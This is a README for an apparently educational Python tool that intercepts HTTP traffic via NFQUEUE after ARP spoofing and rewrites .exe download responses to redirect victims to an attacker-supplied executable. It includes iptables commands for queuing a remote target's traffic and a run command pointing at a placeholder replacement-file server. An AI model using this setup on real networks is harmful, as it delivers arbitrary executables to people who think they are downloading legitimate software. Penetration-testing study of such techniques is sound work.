# 🔁 Replace Download

A **Python 3** network interception utility that monitors unencrypted HTTP traffic via `NFQUEUE` and replaces `.exe` download responses with a redirect to a custom file URL.

## ✨ What It Does

* **NFQUEUE Packet Inspection:** Intercepts live network traffic routed through Linux `iptables` queues.

* **EXE Download Detection:** Identifies unencrypted HTTP responses serving executable (`.exe`) downloads.

* **Custom Redirect Injection:** Rewrites the response to redirect the target client to a replacement file URL (`-u` / `--url`).

## 🛠️ Requirements

* **🐍 Python:** Python 3

* **🐧 Operating System:** Linux with `iptables` and `NFQUEUE` support

* **🔐 Permissions:** Root / `sudo` privileges

* **📦 Dependencies:** Install required packages from `requirements.txt`

```bash
pip install -r requirements.txt
```

## 🔧 Setup

Configure an `iptables` rule to send traffic to `NFQUEUE` before running the script:

```bash
# For a remote target (after ARP spoofing):
sudo iptables -I FORWARD -j NFQUEUE --queue-num 0

# For local machine testing:
sudo iptables -I OUTPUT -j NFQUEUE --queue-num 0
```

## 🚀 Usage

Run the tool with `sudo` and pass your replacement file URL (`-u` / `--url`):

```bash
sudo python3 replace_download.py -u http://your-server.com/replacement.exe
```

| Flag | Option | Description |
| :--- | :--- | :--- |
| 🌐 `-u` | `--url` | Replacement file URL to redirect downloads to |

## 🧹 Cleanup

Flush the `iptables` rules when you are finished:

```bash
sudo iptables --flush
```

## 📝 Notes

* ⚠️ **Root Required:** Must be executed with `sudo` / root privileges to bind to `NFQUEUE` and manage `iptables`.

* 🔓 **HTTP Only:** Only intercepts and modifies unencrypted HTTP traffic (port `80`); HTTPS downloads are not affected.

* 🖥️ **Linux Only:** Relies on Linux `iptables` and `NFQUEUE`.

* 🔒 **Authorized Testing Only:** Use strictly in lab environments or on networks where you have explicit permission.